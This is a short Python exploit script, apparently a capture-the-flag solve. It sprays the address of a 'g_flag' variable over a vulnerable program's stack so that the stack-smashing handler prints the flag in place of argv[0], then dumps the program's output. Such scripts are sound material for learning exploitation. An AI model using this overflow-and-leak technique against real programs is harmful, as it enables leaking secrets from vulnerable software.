import sys, struct, os
# Spray &g_flag (0x404040) over the stack: overwrites argv[0] -> printed as progname by debug_report /
# stack smashing handler. n (qwords) may be tuned via argv[1]; 40-100 works locally.
n = int(sys.argv[1]) if len(sys.argv) > 1 else 70
sys.stdout.buffer.write(struct.pack("<Q", 0x404040) * n + b"\n")
sys.stdout.buffer.flush()
out = b""
while True:
    c = os.read(0, 4096)
    if not c: break
    out += c
sys.stderr.write(out.decode(errors="replace") + "\n")
